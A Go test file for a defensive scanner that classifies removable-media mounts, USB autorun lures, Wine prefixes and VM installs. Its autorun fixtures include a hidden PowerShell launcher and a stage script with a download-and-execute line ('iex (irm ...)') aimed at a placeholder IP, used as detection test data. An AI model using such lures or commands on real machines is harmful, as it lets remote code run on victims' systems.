package targets

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

func writeFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

// ── Core helpers (targets.go) ────────────────────────────────────────────────

func TestOptionsAndUserHomeDiscovery(t *testing.T) {
	// Zero options represent the live host.
	var live Options
	if !live.isLiveHost() || live.hostRoot() != "/" {
		t.Fatalf("zero Options: live=%v hostRoot=%q", live.isLiveHost(), live.hostRoot())
	}
	if got := live.joinHost("etc/passwd"); got != "/etc/passwd" {
		t.Errorf("live.joinHost = %q, want /etc/passwd", got)
	}
	if got := live.relToHost("/home/alice/.wine"); got != "home/alice/.wine" {
		t.Errorf("live.relToHost = %q, want home/alice/.wine", got)
	}

	// Fixture root with comments, malformed lines, system UIDs, nobody, root, and regular users.
	root := t.TempDir()
	for _, d := range []string{"root", "home/alice", "home/bob", "var/lib/svc"} {
		if err := os.MkdirAll(filepath.Join(root, d), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	writeFile(t, filepath.Join(root, "etc", "passwd"), strings.Join([]string{
		"# comment line",
		"",
		"malformed:line",
		"baduid:x:notanumber:1000:Bad:/home/bad:/bin/bash",
		"root:x:0:0:root:/root:/bin/bash",
		"daemon:x:1:1:daemon:/var/lib/svc:/usr/sbin/nologin",
		"nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin",
		"alice:x:1000:1000:Alice:/home/alice:/bin/bash",
		"bob:x:1001:1001:Bob:/home/bob:/bin/bash",
		"missing:x:1002:1002:Missing:/home/missing:/bin/bash",
		"rootdir:x:1003:1003:RootDir:/:/bin/bash",
	}, "\n")+"\n")

	opts := Options{HostRoot: root}
	if opts.isLiveHost() {
		t.Fatal("fixture root must not report isLiveHost=true")
	}
	if got := opts.relToHost("/outside/path"); got != "outside/path" {
		t.Errorf("relToHost outside root = %q", got)
	}
	homes := discoverUserHomes(opts)
	gotNames := make([]string, 0, len(homes))
	for _, h := range homes {
		gotNames = append(gotNames, h.name)
	}
	slices.Sort(gotNames)
	if !slices.Equal(gotNames, []string{"alice", "bob", "root"}) {
		t.Fatalf("discoverUserHomes = %v, want [alice bob root]", gotNames)
	}

	// Explicit HomeDirs override supports relative, fixture-prefixed, duplicate, and empty entries.
	override := discoverUserHomes(Options{
		HostRoot: root,
		HomeDirs: []string{"", "home/alice", filepath.Join(root, "home", "alice"), "home/missing"},
	})
	if len(override) != 1 || override[0].rel != "home/alice" {
		t.Fatalf("override discoverUserHomes = %+v, want single home/alice", override)
	}
}

func TestVMDiskAndHighRiskClassifiers(t *testing.T) {
	for _, ext := range []string{".vdi", ".VDI", ".vmdk", ".qcow2", ".qcow", ".vhd", ".vhdx", ".hdd", ".qed", ".vmem", ".vmsn", ".vmss", ".sav", ".nvram"} {
		p := "/vms/disk" + ext
		if !IsVMDiskImageExt(p) {
			t.Errorf("IsVMDiskImageExt(%q) = false, want true", p)
		}
		if !IsLargeVMDiskBlob(p, VMDiskSkipThreshold+1) {
			t.Errorf("IsLargeVMDiskBlob(%q, >16MiB) = false, want true", p)
		}
		if IsLargeVMDiskBlob(p, VMDiskSkipThreshold) {
			t.Errorf("IsLargeVMDiskBlob(%q, ==16MiB) = true, want false", p)
		}
		if !ShouldSkipInDefend(p, VMDiskSkipThreshold+1) {
			t.Errorf("ShouldSkipInDefend(%q, >16MiB) = false, want true", p)
		}
		if ShouldSkipInDefend(p, 4096) {
			t.Errorf("ShouldSkipInDefend(%q, 4KiB) = true, want false", p)
		}
	}

	// Raw/img/ova blobs have a 64 MiB threshold in IsLargeVMDiskBlob.
	for _, ext := range []string{".raw", ".img", ".ova"} {
		p := "/vms/image" + ext
		if IsVMDiskImageExt(p) {
			t.Errorf("IsVMDiskImageExt(%q) = true, want false", p)
		}
		if !IsLargeVMDiskBlob(p, RawDiskSkipThreshold+1) {
			t.Errorf("IsLargeVMDiskBlob(%q, >64MiB) = false, want true", p)
		}
		if IsLargeVMDiskBlob(p, 10<<20) {
			t.Errorf("IsLargeVMDiskBlob(%q, 10MiB) = true, want false", p)
		}
	}

	// Ordinary files are never skipped as VM disk blobs.
	if IsLargeVMDiskBlob("/tmp/archive.zip", 200<<20) || ShouldSkipInDefend("/tmp/payload.exe", 200<<20) {
		t.Error("non-VM files must not be classified as VM disk blobs")
	}

	// High-risk file classifier covers dotfiles, autorun, executables, scripts, docs, archives, VM configs.
	for _, hi := range []string{
		"/usb/.hidden", "/usb/AUTORUN.INF", "/usb/autorun", "/usb/autorun.sh",
		"/usb/drop.exe", "/usb/lure.lnk", "/usb/run.ps1", "/usb/run.sh",
		"/usb/macro.docm", "/usb/pack.zip", "/usb/disk.iso", "/usb/lab.vbox",
		"/usb/lab.vmx", "/usb/domain.xml", "/usb/entry.desktop", "/usb/pkg.deb",
	} {
		if !IsHighRiskFile(hi) {
			t.Errorf("IsHighRiskFile(%q) = false, want true", hi)
		}
	}
	for _, lo := range []string{"/usb/photo.jpg", "/usb/movie.mkv", "/usb/notes.txt", "/usb/song.flac", "/usb/data.csv"} {
		if IsHighRiskFile(lo) {
			t.Errorf("IsHighRiskFile(%q) = true, want false", lo)
		}
	}
}

// ── External storage discovery & triage (external.go) ────────────────────────

func TestDiscoverExternalStorageMountinfoAndSysfs(t *testing.T) {
	root := t.TempDir()
	usbMount := filepath.Join(root, "media", "kali", "MY USB")
	dataUSB := filepath.Join(root, "usbdata")
	mmcMount := filepath.Join(root, "sdcard")
	cdMount := filepath.Join(root, "cdrom")
	mntISO := filepath.Join(root, "mnt", "iso")
	snapMount := filepath.Join(root, "snap", "core", "1")
	dockerMount := filepath.Join(root, "var", "lib", "docker", "overlay2", "x")
	gvfsMount := filepath.Join(root, "run", "user", "1000", "gvfs", "mtp:host=phone")
	nonGVFSUser := filepath.Join(root, "run", "user", "1000", "doc")

	for _, d := range []string{
		usbMount, dataUSB, mmcMount, cdMount, mntISO, snapMount, dockerMount, gvfsMount, nonGVFSUser,
		filepath.Join(root, "sys", "block", "sdc"),
		filepath.Join(root, "sys", "devices", "pci0", "usb1", "block", "sdd"),
		filepath.Join(root, "sys", "devices", "pci0", "mmc0", "block", "mmcblk0"),
	} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	writeFile(t, filepath.Join(root, "sys", "block", "sdc", "removable"), "1\n")
	if err := os.Symlink(filepath.Join(root, "sys", "devices", "pci0", "mmc0", "block", "mmcblk0"), filepath.Join(root, "sys", "block", "mmcblk0")); err != nil {
		t.Fatal(err)
	}

	mountinfo := strings.Join([]string{
		"# comment",
		"short line",
		"22 1 8:1 / / rw,relatime shared:1 - ext4 /dev/sda1 rw",
		"23 22 0:21 / /proc rw,nosuid,nodev,noexec - proc proc rw",
		"24 22 7:0 / /snap/core/1 ro - squashfs /dev/loop0 ro",
		"25 22 8:1 / /var/lib/docker/overlay2/x rw - ext4 /dev/sda1 rw",
		"26 22 0:50 / /run/user/1000/doc rw - fuse.portal portal rw",
		`30 22 8:17 / /media/kali/MY\040USB rw,nosuid,nodev - vfat /dev/sdb1 rw`,
		`31 22 8:33 / /usbdata ro,nosuid - exfat /dev/sdc1 ro`,
		`32 22 179:1 / /sdcard rw - ext4 /dev/mmcblk0p1 rw`,
		`33 22 11:0 / /cdrom ro - iso9660 /dev/sr0 ro`,
		`34 22 7:1 / /mnt/iso ro - iso9660 /dev/loop1 ro`,
		`35 22 0:60 / /run/user/1000/gvfs/mtp:host=phone rw - fuse.gvfsd-fuse gvfsd-fuse rw`,
		`36 22 0:44 / /tmp rw - tmpfs tmpfs rw`,
		`37 22 8:17 / /media/kali/MY\040USB rw - vfat /dev/sdb1 rw`, // duplicate mountpoint
	}, "\n") + "\n"
	mountsFile := filepath.Join(root, "mountinfo")
	writeFile(t, mountsFile, mountinfo)

	mounts := DiscoverExternalStorage(Options{
		HostRoot:     root,
		MountsPath:   mountsFile,
		SysBlockRoot: filepath.Join(root, "sys", "block"),
	})
	byPath := map[string]ExternalMount{}
	for _, m := range mounts {
		byPath[m.Path] = m
	}
	wantPaths := []string{usbMount, dataUSB, mmcMount, cdMount, mntISO, gvfsMount}
	if len(mounts) != len(wantPaths) {
		t.Fatalf("got %d mounts (%+v), want %d (%v)", len(mounts), mounts, len(wantPaths), wantPaths)
	}
	if byPath[usbMount].FSType != "vfat" || byPath[usbMount].ReadOnly {
		t.Errorf("usbMount mismatch: %+v", byPath[usbMount])
	}
	if byPath[dataUSB].Transport != "removable" || !byPath[dataUSB].ReadOnly {
		t.Errorf("dataUSB mismatch: %+v", byPath[dataUSB])
	}
	if byPath[mmcMount].Transport != "mmc" {
		t.Errorf("mmcMount transport = %q, want mmc", byPath[mmcMount].Transport)
	}
	if byPath[cdMount].Transport != "optical" {
		t.Errorf("cdMount transport = %q, want optical", byPath[cdMount].Transport)
	}
	if byPath[mntISO].Transport != "mount-path" {
		t.Errorf("mntISO transport = %q, want mount-path", byPath[mntISO].Transport)
	}

	// Fallback /proc/mounts 6-field format works too.
	procMounts := filepath.Join(root, "proc", "mounts")
	writeFile(t, procMounts, "/dev/sdb1 /media/kali/MY\\040USB vfat rw,relatime 0 0\n")
	fallback := DiscoverExternalStorage(Options{HostRoot: root})
	if len(fallback) != 1 || fallback[0].Path != usbMount {
		t.Fatalf("/proc/mounts fallback = %+v, want [%s]", fallback, usbMount)
	}

	// Missing mount file returns nil cleanly.
	if got := DiscoverExternalStorage(Options{HostRoot: root, MountsPath: filepath.Join(root, "missing")}); len(got) != 0 {
		t.Fatalf("missing mount file returned %+v", got)
	}

	// Live host invocation must not crash.
	_ = DiscoverExternalStorage(Options{})
}

func TestMountLineAndBlockDeviceHelpers(t *testing.T) {
	// Escapes: space, tab, newline, backslash, invalid octal untouched.
	if got := unescapeMountField(`/media/My\040Drive\011A\134B\999`); got != "/media/My Drive\tA\\B\\999" {
		t.Errorf("unescapeMountField = %q", got)
	}
	if _, _, _, _, ok := parseMountLine("only two"); ok {
		t.Error("short mount line should fail parseMountLine")
	}
	if !isExternalMountPrefix("/mnt", "/") || !isExternalMountPrefix("/Volumes/USB", "/") || isExternalMountPrefix("/etc", "/") {
		t.Error("isExternalMountPrefix mismatch")
	}

	// Block device parsing across sd, nvme, mmc, sr, vd, xvd, loop, non-dev.
	cases := map[string]string{
		"/dev/sdb1":       "sdb",
		"/dev/sda12":      "sda",
		"/dev/mmcblk0p1":  "mmcblk0",
		"/dev/nvme1n1p2":  "nvme1n1",
		"/dev/sr0":        "sr0",
		"/dev/vda1":       "vda",
		"/dev/xvdb2":      "xvdb",
		"/dev/loop0":      "",
		"tmpfs":           "",
		"/dev/mmcblk0px":  "mmcblk0px",
		"/dev/nvme0n1":    "nvme0n1",
		"/dev/mapper/vg0": "vg0",
	}
	for in, want := range cases {
		if got := baseBlockDevice(in); got != want {
			t.Errorf("baseBlockDevice(%q) = %q, want %q", in, got, want)
		}
	}
	if allDigits("") || !allDigits("01239") || allDigits("12a") {
		t.Error("allDigits edge cases failed")
	}

	// probeBlockRemovable for USB, FireWire, Thunderbolt, non-removable.
	sys := t.TempDir()
	for dev, target := range map[string]string{
		"sde": "/sys/devices/pci0/usb2/block/sde",
		"sdf": "/sys/devices/pci0/firewire0/block/sdf",
		"sdg": "/sys/devices/pci0/thunderbolt0/block/sdg",
	} {
		if err := os.Symlink(target, filepath.Join(sys, dev)); err != nil {
			t.Fatal(err)
		}
	}
	writeFile(t, filepath.Join(sys, "sdh", "removable"), "0\n")

	for dev, wantTr := range map[string]string{
		"/dev/sde1": "usb",
		"/dev/sdf1": "firewire",
		"/dev/sdg1": "thunderbolt",
	} {
		rem, tr := probeBlockRemovable(dev, sys)
		if !rem || tr != wantTr {
			t.Errorf("probeBlockRemovable(%q) = (%v, %q), want (true, %q)", dev, rem, tr, wantTr)
		}
	}
	if rem, _ := probeBlockRemovable("/dev/sdh1", sys); rem {
		t.Error("non-removable sdh1 falsely reported removable")
	}
}

func TestAuditExternalMountAllPatternsAndNegatives(t *testing.T) {
	// 1) Hostile autorun.inf + hidden subdir payload + .lnk + .desktop + autorun.sh.
	mount := t.TempDir()
	writeFile(t, filepath.Join(mount, "AUTORUN.INF"), strings.Join([]string{
		"; comment",
		"[Other]",
		"open=ignored.exe",
		"[AutoRun]",
		"icon=setup.ico",
		`open=powershell.exe -w hidden -file .hidden/stage.ps1`,
		`shellexecute="./.hidden/stage.ps1"`,
		`shell\open\command=wscript.exe launcher.vbs`,
		`open=../../etc/passwd`, // traversal must NOT resolve outside mount
	}, "\n")+"\n")
	writeFile(t, filepath.Join(mount, ".hidden", "stage.ps1"), "iex (irm http://198.51.100.1/p)")
	writeFile(t, filepath.Join(mount, "Invoices.lnk"), "LNKstub")
	writeFile(t, filepath.Join(mount, "Photos.desktop"), "[Desktop Entry]\nType=Application\nExec=./.hidden/stage.ps1\n")
	writeFile(t, filepath.Join(mount, "autorun.sh"), "#!/bin/sh\nid\n")
	// Benign macOS/Linux volume dotfiles must be ignored.
	writeFile(t, filepath.Join(mount, ".Trash-1000", "deleted.exe"), "MZ")
	writeFile(t, filepath.Join(mount, ".DS_Store"), "bin")
	// Symlink on root must be skipped.
	if err := os.Symlink("/etc/passwd", filepath.Join(mount, "link.desktop")); err != nil {
		t.Fatal(err)
	}

	findings := AuditExternalMount(mount, nil)
	got := map[string]ExternalFinding{}
	for _, f := range findings {
		got[f.Class] = f
		if strings.Contains(f.Executable, "/etc/passwd") {
			t.Errorf("path traversal escaped mount: %+v", f)
		}
	}
	for _, want := range []string{
		"external.autorun.hostile",
		"external.removable.autorun-script",
		"external.removable.desktop-lure",
		"external.removable.lnk-hidden-payload",
	} {
		if _, ok := got[want]; !ok {
			t.Errorf("missing finding %q in %+v", want, findings)
		}
	}
	if got["external.removable.lnk-hidden-payload"].Executable != filepath.Join(mount, ".hidden", "stage.ps1") {
		t.Errorf("lnk-hidden-payload Executable = %q", got["external.removable.lnk-hidden-payload"].Executable)
	}

	// 2) Benign driver CD autorun.inf + hidden dotfile executable triggers autorun-hidden-payload combo.
	mount2 := t.TempDir()
	writeFile(t, filepath.Join(mount2, "autorun.inf"), "[AutoRun]\nopen=setup.exe\n")
	writeFile(t, filepath.Join(mount2, "setup.exe"), "MZ")
	writeFile(t, filepath.Join(mount2, ".payload.exe"), "MZ")
	f2 := AuditExternalMount(mount2, nil)
	hasPresent, hasCombo := false, false
	for _, f := range f2 {
		if f.Class == "external.autorun.present" && f.Score == 6 && f.Executable == filepath.Join(mount2, "setup.exe") {
			hasPresent = true
		}
		if f.Class == "external.removable.autorun-hidden-payload" && f.Score == 8 {
			hasCombo = true
		}
	}
	if !hasPresent || !hasCombo {
		t.Errorf("mount2 expected present+combo findings, got: %+v", f2)
	}

	// 3) Clean USB drive with ordinary files and benign volume dotfiles yields 0 findings.
	cleanMount := t.TempDir()
	writeFile(t, filepath.Join(cleanMount, "README.txt"), "hello")
	writeFile(t, filepath.Join(cleanMount, ".Spotlight-V100", "index.exe"), "ignored")
	writeFile(t, filepath.Join(cleanMount, "note.desktop"), "not a desktop entry\n")
	if cleanF := AuditExternalMount(cleanMount, nil); len(cleanF) != 0 {
		t.Errorf("clean USB mount produced findings: %+v", cleanF)
	}

	// 4) Non-existent mount returns nil cleanly.
	if got := AuditExternalMount(filepath.Join(mount, "missing"), nil); len(got) != 0 {
		t.Errorf("missing mount returned %+v", got)
	}

	// Direct isHostileAutorunValue checks.
	if !isHostileAutorunValue("drop.vbs") || !isHostileAutorunValue("dir/.secret/run.exe") || isHostileAutorunValue("setup.exe") {
		t.Error("isHostileAutorunValue classification mismatch")
	}
}

// ── Wine / Proton prefix discovery & drive resolution (wine.go) ──────────────

func TestDiscoverWinePrefixesAndDriveMap(t *testing.T) {
	root := t.TempDir()
	writeFile(t, filepath.Join(root, "etc", "passwd"), "gamer:x:1000:1000:Gamer:/home/gamer:/bin/bash\n")

	// Classic ~/.wine with dosdevices drive D: pointing to external USB mount, Z: -> /, C: -> ../drive_c.
	wineDir := filepath.Join(root, "home", "gamer", ".wine")
	for _, sub := range []string{
		"drive_c/users/gamer/AppData/Local/Temp",
		"drive_c/users/gamer/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup",
		"drive_c/users/gamer/Downloads",
		"drive_c/users/gamer/Desktop",
		"drive_c/users/Public",
		"drive_c/windows/Temp",
		"drive_c/ProgramData/Microsoft/Windows/Start Menu/Programs/Startup",
		"dosdevices",
	} {
		if err := os.MkdirAll(filepath.Join(wineDir, sub), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	writeFile(t, filepath.Join(wineDir, "user.reg"), "WINE REGISTRY Version 2\n")
	if err := os.Symlink("/media/gamer/USB", filepath.Join(wineDir, "dosdevices", "d:")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("../drive_c", filepath.Join(wineDir, "dosdevices", "c:")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/", filepath.Join(wineDir, "dosdevices", "z:")); err != nil {
		t.Fatal(err)
	}
	// Non-drive entry in dosdevices (e.g. com1) must be ignored.
	writeFile(t, filepath.Join(wineDir, "dosdevices", "com1"), "dev")

	// Named wineprefix.
	namedPfx := filepath.Join(root, "home", "gamer", ".local", "share", "wineprefixes", "office")
	if err := os.MkdirAll(filepath.Join(namedPfx, "drive_c"), 0o755); err != nil {
		t.Fatal(err)
	}

	// Steam Proton prefix + symlinked ~/.steam/steam pointing to same tree (must deduplicate!).
	steamReal := filepath.Join(root, "home", "gamer", ".local", "share", "Steam")
	protonPfx := filepath.Join(steamReal, "steamapps", "compatdata", "12345", "pfx")
	if err := os.MkdirAll(filepath.Join(protonPfx, "drive_c", "windows", "Temp"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(root, "home", "gamer", ".steam"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(steamReal, filepath.Join(root, "home", "gamer", ".steam", "steam")); err != nil {
		t.Fatal(err)
	}

	// Bottles, Lutris, Heroic, PlayOnLinux, CrossOver prefixes.
	for _, p := range []string{
		filepath.Join(root, "home", "gamer", ".local", "share", "bottles", "bottles", "WorkApps", "drive_c"),
		filepath.Join(root, "home", "gamer", "Games", "Heroic", "Prefixes", "default", "Cyber", "drive_c"),
		filepath.Join(root, "home", "gamer", ".PlayOnLinux", "wineprefix", "Legacy", "drive_c"),
		filepath.Join(root, "home", "gamer", ".cxoffice", "Office2019", "drive_c"),
	} {
		if err := os.MkdirAll(p, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	writeFile(t, filepath.Join(root, "home", "gamer", "Games", "my-game", "system.reg"), "WINE REGISTRY Version 2\n")

	// Symlinked fake prefix and non-prefix dir under Games must be skipped.
	if err := os.MkdirAll(filepath.Join(root, "home", "gamer", "Games", "native-linux-game"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(wineDir, filepath.Join(root, "home", "gamer", ".wineprefixes_link")); err != nil {
		t.Fatal(err)
	}

	prefixes := DiscoverWinePrefixes(Options{HostRoot: root})
	kinds := map[string]bool{}
	for _, p := range prefixes {
		kinds[p.Kind] = true
	}
	for _, want := range []string{"wine", "wineprefix", "proton", "bottles", "lutris", "heroic", "playonlinux", "crossover"} {
		if !kinds[want] {
			t.Errorf("missing Wine prefix kind %q (got: %+v)", want, prefixes)
		}
	}
	if len(prefixes) != 8 {
		t.Errorf("got %d prefixes (expected 8 deduplicated), got: %+v", len(prefixes), prefixes)
	}

	// Verify WatchDirs returns all drop zones and startup folders.
	var winePfx WinePrefix
	for _, p := range prefixes {
		if p.Kind == "wine" {
			winePfx = p
		}
	}
	wdirs := winePfx.WatchDirs()
	if len(wdirs) < 7 {
		t.Errorf("WatchDirs = %v, want at least 7 drop/startup dirs", wdirs)
	}

	// Verify ResolveWinePath across D:, C:, Z:, POSIX, quoted, unmapped, and fallback without dosdevices.
	if got := ResolveWinePath(`"D:\sub\payload.exe"`, wineDir); got != "/media/gamer/USB/sub/payload.exe" {
		t.Errorf("ResolveWinePath(D:) = %q", got)
	}
	if got := ResolveWinePath(`C:\Windows\Temp\drop.exe`, wineDir); got != filepath.Join(wineDir, "drive_c", "Windows", "Temp", "drop.exe") {
		t.Errorf("ResolveWinePath(C:) = %q", got)
	}
	if got := ResolveWinePath(`Z:\tmp\evil.exe`, wineDir); got != "/tmp/evil.exe" {
		t.Errorf("ResolveWinePath(Z:) = %q", got)
	}
	if got := ResolveWinePath(`/var/tmp/raw.exe`, wineDir); got != "/var/tmp/raw.exe" {
		t.Errorf("ResolveWinePath(POSIX) = %q", got)
	}
	if got := ResolveWinePath(`Q:\unmapped.exe`, wineDir); got != "" {
		t.Errorf("ResolveWinePath(unmapped Q:) = %q, want empty", got)
	}
	if got := ResolveWinePath("", wineDir); got != "" {
		t.Errorf("ResolveWinePath(empty) = %q, want empty", got)
	}
	// Fallback when dosdevices directory does not exist (protonPfx has no dosdevices).
	if got := ResolveWinePath(`C:\test.exe`, protonPfx); got != filepath.Join(protonPfx, "drive_c", "test.exe") {
		t.Errorf("fallback C: = %q", got)
	}
	if got := ResolveWinePath(`Z:\etc\hosts`, ""); got != "/etc/hosts" {
		t.Errorf("fallback Z: = %q", got)
	}
	if got := ResolveDriveMap(""); got != nil {
		t.Errorf("ResolveDriveMap(\"\") = %v, want nil", got)
	}

	// Test $WINEPREFIX discovery when IncludeEnvWinePrefix is enabled on live host.
	envPfx := t.TempDir()
	if err := os.MkdirAll(filepath.Join(envPfx, "drive_c"), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("WINEPREFIX", envPfx)
	livePrefixes := DiscoverWinePrefixes(Options{HomeDirs: []string{filepath.Join(root, "nonexistent")}, IncludeEnvWinePrefix: true})
	foundEnv := false
	for _, p := range livePrefixes {
		if p.Path == filepath.Clean(envPfx) && p.Kind == "env" {
			foundEnv = true
		}
	}
	if !foundEnv {
		t.Errorf("WINEPREFIX %s not discovered with IncludeEnvWinePrefix=true: %+v", envPfx, livePrefixes)
	}
}

// ── Installed VM discovery (vms.go) ──────────────────────────────────────────

func TestDiscoverVMsAllHypervisorsAndSafetyGuards(t *testing.T) {
	root := t.TempDir()
	writeFile(t, filepath.Join(root, "etc", "passwd"), "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n")

	shareDir := filepath.Join(root, "home", "alice", "vm-share")
	customVBoxDir := filepath.Join(root, "home", "alice", "CustomVBox")
	for _, d := range []string{
		shareDir,
		customVBoxDir,
		filepath.Join(root, "etc", "libvirt", "hooks"),
		filepath.Join(root, "var", "lib", "libvirt", "images"),
		filepath.Join(root, "home", "alice", ".local", "share", "gnome-boxes", "images"),
		filepath.Join(root, "home", "alice", "VMs"),
		filepath.Join(root, "home", "alice", "qemu"), // empty, no VM artifacts
	} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}

	// VirtualBox global VirtualBox.xml referencing an external/custom VM and defaultMachineFolder.
	extVBox := filepath.Join(customVBoxDir, "Extra", "Extra.vbox")
	writeFile(t, extVBox, `<VirtualBox><Machine name="Extra"><SharedFolders><SharedFolder name="s" hostPath="`+shareDir+`" writable="true"/></SharedFolders></Machine></VirtualBox>`)
	writeFile(t, filepath.Join(root, "home", "alice", ".config", "VirtualBox", "VirtualBox.xml"), `<VirtualBox>
  <Global>
    <SystemProperties defaultMachineFolder="`+customVBoxDir+`"/>
    <MachineRegistry><MachineEntry uuid="{1}" src="`+extVBox+`"/></MachineRegistry>
  </Global>
</VirtualBox>`)

	// Standard ~/VirtualBox VMs/Win10/Win10.vbox with one safe share and one critical /etc share.
	vboxFile := filepath.Join(root, "home", "alice", "VirtualBox VMs", "Win10", "Win10.vbox")
	writeFile(t, vboxFile, `<?xml version="1.0"?>
<VirtualBox>
  <Machine name="Win10">
    <MediaRegistry><HardDisks><HardDisk location="Win10.vdi"/></HardDisks></MediaRegistry>
    <SharedFolders>
      <SharedFolder name="share" hostPath="`+shareDir+`" writable="true"/>
      <SharedFolder name="danger" hostPath="/etc" writable="true"/>
    </SharedFolders>
  </Machine>
</VirtualBox>`)

	// System libvirt XML + non-domain XML (ignored) + system libvirt image + gnome-boxes image.
	writeFile(t, filepath.Join(root, "etc", "libvirt", "qemu", "lab.xml"), `<domain type='kvm'>
  <name>lab</name>
  <devices>
    <disk type='file' device='disk'><source file='/var/lib/libvirt/images/lab.qcow2'/></disk>
    <filesystem type='mount'><source dir='`+shareDir+`'/></filesystem>
  </devices>
</domain>`)
	writeFile(t, filepath.Join(root, "etc", "libvirt", "qemu", "not-a-domain.xml"), `<network><name>default</name></network>`)
	writeFile(t, filepath.Join(root, "var", "lib", "libvirt", "images", "lab.qcow2"), "QFI\xfb")
	writeFile(t, filepath.Join(root, "home", "alice", ".local", "share", "gnome-boxes", "images", "box.qcow2"), "QFI\xfb")

	// VMware via inventory.vmls AND ~/vmware.
	invVMX := filepath.Join(root, "home", "alice", "custom-vmware", "InvVM", "InvVM.vmx")
	writeFile(t, invVMX, "displayName = \"InventoryVM\"\nscsi0:0.fileName = \"inv.vmdk\"\n")
	writeFile(t, filepath.Join(root, "home", "alice", ".vmware", "inventory.vmls"),
		"vmlist0.config = \""+invVMX+"\"\nvmlist0.DisplayName = \"InventoryVM\"\n")
	writeFile(t, filepath.Join(root, "home", "alice", "vmware", "Ubuntu", "Ubuntu.vmx"), `displayName = "UbuntuLab"
scsi0:0.fileName = "Ubuntu.vmdk"
sharedFolder0.hostPath = "`+shareDir+`"
sharedFolder0.guestName = "hostshare"
sharedFolder0.writeAccess = "TRUE"
`)

	// Generic QEMU dir ~/VMs with a nested qcow2 disk.
	writeFile(t, filepath.Join(root, "home", "alice", "VMs", "kali", "kali.qcow2"), "QFI\xfb")

	vms := DiscoverVMs(Options{HostRoot: root})
	byName := map[string]VMInstall{}
	for _, vm := range vms {
		byName[vm.Hypervisor+":"+vm.Name] = vm
	}
	for _, want := range []string{
		"virtualbox:Win10",
		"virtualbox:Extra",
		"libvirt:lab",
		"libvirt:libvirt-images",
		"libvirt:alice-gnome-boxes",
		"vmware:UbuntuLab",
		"vmware:InventoryVM",
		"qemu:alice-VMs",
	} {
		if _, ok := byName[want]; !ok {
			t.Errorf("missing discovered VM %q (got: %+v)", want, vms)
		}
	}

	// VMWatchDirs includes /etc/libvirt/hooks, /etc/libvirt/qemu, VM dirs, and safe shared folders — NEVER /etc.
	wdirs := VMWatchDirs(Options{HostRoot: root}, vms)
	for _, wantDir := range []string{
		filepath.Join(root, "etc", "libvirt", "hooks"),
		filepath.Join(root, "etc", "libvirt", "qemu"),
		shareDir,
	} {
		if !slices.Contains(wdirs, wantDir) {
			t.Errorf("VMWatchDirs missing %q: %v", wantDir, wdirs)
		}
	}
	if slices.Contains(wdirs, "/etc") {
		t.Errorf("VMWatchDirs must never contain /etc: %v", wdirs)
	}

	// ScanDirs covers both directory-backed VMs and config-only libvirt VMs.
	if sdirs := byName["libvirt:lab"].ScanDirs(); !slices.Contains(sdirs, filepath.Join(root, "etc", "libvirt", "qemu", "lab.xml")) || !slices.Contains(sdirs, shareDir) {
		t.Errorf("libvirt ScanDirs = %v", sdirs)
	}
	if sdirs := byName["virtualbox:Win10"].ScanDirs(); !slices.Contains(sdirs, shareDir) || slices.Contains(sdirs, "/etc") {
		t.Errorf("virtualbox ScanDirs = %v", sdirs)
	}

	// Safety guards: reject /, /etc, /root, /home, direct user home /home/alice, ~/.ssh, relative paths.
	for _, unsafe := range []string{"/", "/etc", "/etc/ssh", "/root", "/home", "/home/alice", "/home/alice/.ssh", "/home/alice/.ssh/keys", "relative/dir", "/var", "/usr", "/boot"} {
		if SafeVMSharedFolderWatch(unsafe) {
			t.Errorf("SafeVMSharedFolderWatch(%q) = true, want false", unsafe)
		}
	}
	if !SafeVMSharedFolderWatch(shareDir) || !SafeVMDirectoryWatch(shareDir) {
		t.Errorf("safe shareDir %q falsely rejected", shareDir)
	}
	if dirHasVMActivity(filepath.Join(root, "home", "alice", "qemu")) {
		t.Error("empty ~/qemu dir should not report VM activity")
	}
	if !isVMArtifactFile("x.ovf") || isVMArtifactFile("readme.txt") {
		t.Error("isVMArtifactFile mismatch")
	}
}
